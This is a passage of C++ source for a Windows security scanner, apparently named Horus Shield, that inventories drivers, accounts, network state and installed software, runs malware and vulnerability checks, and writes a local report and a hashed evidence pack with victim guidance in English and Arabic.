    std::vector<horus::FirewallProfile> fwp;
    std::vector<horus::FirewallRule> fwr;
    horus::win::firewall(fwp, fwr);
    const auto drv = horus::win::drivers();
    const auto kp = horus::win::kernelProtection();
    const auto apps = horus::win::installedApps();
    const auto os = horus::win::osInfo();
    const std::string day = horus::win::today();
    const auto logs = horus::win::eventLogs(14);
    std::string mySid;
    const auto accts = horus::win::accounts(&mySid);
    const auto hj = horus::win::hijacks();
    const auto wmi = horus::win::wmiConsumers();
    const auto net = horus::win::netState();
    const auto devices = horus::win::homeDevices();
    bool routerAnswered = false, upnpTimeout = false;
    const auto upnp = horus::win::portMappings(&routerAnswered, &upnpTimeout);
    const auto exts = horus::win::extensions();
    const auto forced = horus::win::forcedExtensions();
    const auto procs = horus::win::runningPrograms();
    const auto recent = horus::win::recentFiles(30);
    if (inventory) {
        size_t drvRunning = 0, drvUnsigned = 0;
        for (const auto& d : drv) { drvRunning += d.running; drvUnsigned += d.file.exists && d.file.signature != "Valid"; }
        std::printf("drivers\tcount=%zu\trunning=%zu\tnot-valid=%zu\tblocklist=%s\thvci=%s\n", drv.size(), drvRunning, drvUnsigned,
                    kp.blocklist ? (*kp.blocklist ? "1" : "0") : "?", kp.hvci ? (*kp.hvci ? "1" : "0") : "?");
        std::printf("os\tbuild=%d.%d\tedition=%s\ttype=%s\tversion=%s\tinsider=%d\tcycle=%s\ttoday=%s\n", os.build, os.ubr, os.editionId.c_str(),
                    os.installationType.c_str(), os.displayVersion.c_str(), os.insider, [&] { auto c = horus::intel::windowsCycle(os, pack); return c ? c->cycle.c_str() : "?"; }(),
                    day.c_str());
        std::printf("events\tsecurity=%d\tcleared=%zu\tfailed=%d\taccounts=%zu\tnewservices=%zu\trdp=%zu\tscriptblocks=%zu\n", logs.securityReadable,
                    logs.cleared.size(), logs.failedLogons, logs.accounts.size(), logs.newServices.size(), logs.rdp.size(), logs.scriptBlocks.size());
        size_t admins = 0;
        for (const auto& a : accts) admins += a.admin;
        std::printf("accounts\tcount=%zu\tadmins=%zu\tme=%s\tifeo=%zu\tsilentexit=%zu\twmi=%zu\n", accts.size(), admins, mySid.c_str(), hj.ifeoDebuggers.size(),
                    hj.silentExit.size(), wmi.size());
        size_t inProg = 0, unknown = 0;
        for (const auto& r : net.roots) { inProg += r.inProgram.value_or(false); unknown += !r.inProgram.has_value(); }
        std::printf("net\thosts=%zu\tproxy=%d\tdns=%zu\tcache=%zu\tconnections=%zu\twifi=%s\troots=%zu\tin-program=%zu\tlist-missing=%zu\n", net.hosts.size(),
                    net.proxyEnable, net.dnsServers.size(), net.dnsCache.size(), net.connections.size(),
                    net.wifiAvailable ? std::to_string(net.wifi.size()).c_str() : "unavailable", net.roots.size(), inProg, unknown);
        for (const auto& r : net.roots)
            if (!r.builtIn && !r.inProgram.value_or(false)) std::printf("root\t%s\t%s\t%s\n", r.thumbprint.c_str(), r.store.c_str(), r.subject.c_str());
        size_t gwCount = 0;
        for (const auto& d : devices) gwCount += d.gateway;
        std::printf("home\tdevices=%zu\tgateways=%zu\tupnp-router=%d\tupnp-timeout=%d\tmappings=%zu\n", devices.size(), gwCount, routerAnswered, upnpTimeout, upnp.size());
        for (const auto& d : devices) std::printf("device\t%s\t%s\t%s%s\n", d.ip.c_str(), d.mac.c_str(), horus::home::vendor(d.mac, pack).c_str(), d.gateway ? "\t[gateway]" : "");
        std::printf("browser\textensions=%zu\tforced=%zu\tuser-folder-programs=%zu\trecent=%zu\n", exts.size(), forced.size(), procs.size(), recent.size());
        for (const auto& x : exts) std::printf("ext\t%s\t%s\t%s\tloc=%d\n", x.browser.c_str(), x.id.c_str(), x.name.c_str(), x.location);
        std::printf("software\tinstalled=%zu\tkev-catalog=%s\tkev-apps=%zu\n", apps.size(), pack.kevCatalog.c_str(), pack.kevApps.size());
        for (const auto& d : drv)
            if (d.file.signature != "Valid") std::printf("driver\t%s\t%s\t%s\n", d.name.c_str(), d.file.signature.c_str(), d.file.path.c_str());
        std::printf("defender\tread=%d\trealtime=%d\tamservice=%d\ttamper=%s\tsigage=%d\texclusions=%zu\thidden=%d\tthreats=%zu\n", av.defenderRead,
                    av.realTime, av.amService, av.tamper ? (*av.tamper ? "1" : "0") : "?", av.signatureAgeDays, av.exclusions.size(),
                    av.exclusionsHidden, av.threats.size());
        std::printf("intel\tloaded=%d\tgenerated=%s\tmalware=%zu\tdrivers=%zu\tpopularfile=%d\tnote=%s\n", pack.loaded, pack.generatedAt.c_str(),
                    pack.malwareSha256.size(), pack.drivers.size(), pack.popularFileM > 0 && pack.popular.m == pack.popularFileM ? 1 : 0, intelWhy.c_str());
        std::printf("securitycenter\tread=%d\tproducts=%zu\n", av.securityCenterRead, av.products.size());
        for (const auto& p : av.products) std::printf("av\t%s\tenabled=%d\tuptodate=%d\n", p.name.c_str(), p.enabled, p.upToDate);
        for (const auto& p : fwp) std::printf("fwprofile\t%s\tenabled=%d\tinboundblocked=%d\n", p.name.c_str(), p.enabled, p.inboundBlocked);
        std::printf("fwrules\tinbound-allow=%zu\n", fwr.size());
        // what was read, for the CI log: kind, name, signature, path (no hashes, no user data beyond paths)
        for (const auto& a : items) std::printf("%s\t%s\t%s\t%s\n", a.kind.c_str(), a.name.c_str(), a.file.signature.c_str(), a.file.path.c_str());
        std::printf("items=%zu\n", items.size());
        return 0;
    }
    int unsignedCount = 0;
    auto fs = horus::checkAutostarts(items, &unsignedCount);
    auto rat = horus::checkRemoteTools(items);
    fs.insert(fs.end(), rat.begin(), rat.end());
    auto known = horus::intel::checkKnownMalware(items, pack);
    fs.insert(fs.end(), known.begin(), known.end());
    auto kev = horus::intel::checkKev(apps, pack);
    fs.insert(fs.end(), kev.begin(), kev.end());
    auto vul = horus::intel::checkVulns(apps, pack, kev);
    fs.insert(fs.end(), vul.begin(), vul.end());
    auto eol = horus::intel::checkEol(apps, pack, day);
    fs.insert(fs.end(), eol.begin(), eol.end());
    for (auto& v : {horus::sys::checkAccounts(accts, mySid), horus::sys::checkHijacks(hj), horus::sys::checkWmi(wmi)}) fs.insert(fs.end(), v.begin(), v.end());
    for (auto& v : {horus::net::checkRedirect(net), horus::net::checkC2(net, pack), horus::net::checkWifi(net), horus::net::checkRoots(net)})
        fs.insert(fs.end(), v.begin(), v.end());
    for (auto& v : {horus::home::checkDevices(devices, pack), horus::home::checkPortMappings(upnp)}) fs.insert(fs.end(), v.begin(), v.end());
    for (auto& v : {horus::files::checkForced(forced), horus::files::checkExtensions(exts), horus::files::checkRunning(procs), horus::files::checkRecent(recent, pack)})
        fs.insert(fs.end(), v.begin(), v.end());
    auto evf = horus::events::check(logs);
    fs.insert(fs.end(), evf.begin(), evf.end());
    auto win = horus::intel::checkWindows(os, pack, day);
    fs.insert(fs.end(), win.begin(), win.end());
    auto drf = horus::intel::checkDrivers(drv, pack, kp);
    fs.insert(fs.end(), drf.begin(), drf.end());
    auto avf = horus::checkAntivirus(av);
    fs.insert(fs.end(), avf.begin(), avf.end());
    auto fwf = horus::checkFirewall(fwp, fwr);
    fs.insert(fs.end(), fwf.begin(), fwf.end());
    auto hosts = horus::checkScriptHosts(items);
    fs.insert(fs.end(), hosts.begin(), hosts.end());
    {
        const auto br = horus::win::baitRecord();
        auto bf = horus::bait::check(br, horus::win::baitSeen(br));
        fs.insert(fs.end(), bf.begin(), bf.end());
    }
    if (kidsMode) {
        horus::kids::State ks;
        for (const auto& a : accts) if (a.sid == mySid) { ks.childIsAdmin = a.admin; ks.childAccount = a.name; }
        ks.dnsServers = net.dnsServers;
        ks.apps = apps;
        ks.browserDns = horus::win::browserDns();
        auto kf = horus::kids::check(ks);
        fs.insert(fs.end(), kf.begin(), kf.end());
    }
    auto usbf = horus::usb::check(horus::win::usbEntries(usbRoot), pack);
    fs.insert(fs.end(), usbf.begin(), usbf.end());
    // the person's allow list: finding keys and SHA-256 hashes only; strong indicators cannot be hidden by it
    std::string allowErr;
    const std::string allowText = slurp(appDir() / "allowlist.json");
    const auto allow = allowText.empty() ? horus::report::AllowList{} : horus::report::parseAllowList(allowText, &allowErr);
    const stdfs::path reports = appDir() / "reports";
    const auto rep = horus::report::build(fs, allow, previousScore(reports));
    SYSTEMTIME t;
    GetSystemTime(&t);
    char iso[32], stamp[32];
    std::snprintf(iso, sizeof iso, "%04u-%02u-%02uT%02u:%02u:%02uZ", t.wYear, t.wMonth, t.wDay, t.wHour, t.wMinute, t.wSecond);
    std::snprintf(stamp, sizeof stamp, "%04u%02u%02u-%02u%02u%02u", t.wYear, t.wMonth, t.wDay, t.wHour, t.wMinute, t.wSecond);
    const std::string json = horus::report::toJson(rep, iso);
    if (!noSave) saveReport(reports, stamp, json);
    if (!evidenceDir.empty()) {
        // the evidence pack: what was found and everything read, with a SHA-256 for each file, for an expert or the police
        const stdfs::path dir = stdfs::path(evidenceDir) / (std::string("HorusShield-evidence-") + stamp);
        std::error_code ec;
        stdfs::create_directories(dir, ec);
        auto write = [&](const char* name, const std::string& body) { std::ofstream(dir / name, std::ios::binary | std::ios::trunc) << body; return body; };
        std::vector<std::pair<std::string, std::string>> files;
        files.emplace_back("report.json", write("report.json", json));
        std::string t = "kind\tname\tpath\tsignature\tsigner\tsha256\tcommand\n";
        auto row = [&](const std::string& kind, const std::string& name, const horus::FileInfo& f, const std::string& cmd) {
            t += kind + "\t" + name + "\t" + f.path + "\t" + f.signature + "\t" + f.signer + "\t" + f.sha256 + "\t" + cmd + "\n";
        };
        for (const auto& it : items) row(it.kind, it.name, it.file, it.command);
        for (const auto& d : drv) row("driver", d.name, d.file, "");
        for (const auto& p : procs) row("process", p.name, p.file, p.commandLine);
        for (const auto& r : recent) row("recent", r.modified, r.file, "");
        files.emplace_back("files.tsv", write("files.tsv", t));
        std::string n = "dns servers:";
        for (const auto& d : net.dnsServers) n += " " + d;
        n += "\nproxy: " + std::string(net.proxyEnable ? "on " : "off ") + net.proxyServer + " " + net.autoConfigUrl + "\n\nhosts file:\n";
        for (const auto& h : net.hosts) n += h + "\n";
        n += "\nconnections (process, remote, port):\n";
        for (const auto& c : net.connections) n += c.process + "\t" + c.remote + "\t" + std::to_string(c.port) + "\n";
        n += "\ndns cache:\n";
        for (const auto& d : net.dnsCache) n += d + "\n";
        files.emplace_back("network.txt", write("network.txt", n));
        files.emplace_back("README.txt", write("README.txt",
            "Horus Shield evidence pack\r\nMade on this computer at " + std::string(iso) + ". Nothing was sent anywhere. manifest.sha256 holds the SHA-256 of every file, so anyone can check nothing was changed.\r\n"
            "1. Disconnect the computer from the internet. 2. Do not sign in to important accounts from it. 3. Change your passwords from another device. "
            "4. Keep this folder as it is (copy it to a USB drive). 5. Give it to a digital forensics expert, or to the police's cybercrime unit with your report.\r\n\r\n"
            "حزمة أدلة من حورس شيلد\r\nأُنشئت على هذا الجهاز ولم يُرسل منها شيء. يحتوي manifest.sha256 على بصمة SHA-256 لكل ملف للتحقق من أنه لم يتغيّر.\r\n"
            "1. افصل الجهاز عن الإنترنت. 2. لا تدخل إلى حساباتك المهمة منه. 3. غيّر كلمات المرور من جهاز آخر. 4. احتفظ بهذا المجلد كما هو (انسخه على وحدة USB). 5. سلّمه لمحقق رقمي، أو لمباحث الإنترنت مع بلاغك.\r\n\r\n"
            "1. افصل الجهاز عن النت. 2. ماتدخلش على حساباتك المهمة منه. 3. غيّر باسورداتك من جهاز تاني. 4. خلّي الفولدر ده زي ما هو (انسخه على فلاشة). 5. ادّيه لمحقق رقمي، أو لمباحث الإنترنت مع البلاغ بتاعك.\r\n"));
        std::string manifest;
        for (const auto& [name, body] : files) {
            static const char* x = "0123456789abcdef";
            std::string h;
            for (auto b : horus::intel::sha256(body)) { h += x[b >> 4]; h += x[b & 15]; }
            manifest += h + "  " + name + "\n";
        }
        write("manifest.sha256", manifest);
        std::fprintf(stderr, "evidence pack: %s\n", dir.string().c_str());
    }
    if (!allowErr.empty()) std::fprintf(stderr, "allowlist.json not read: %s\n", allowErr.c_str());
    std::printf("%s\n", json.c_str());
    return 0;
}
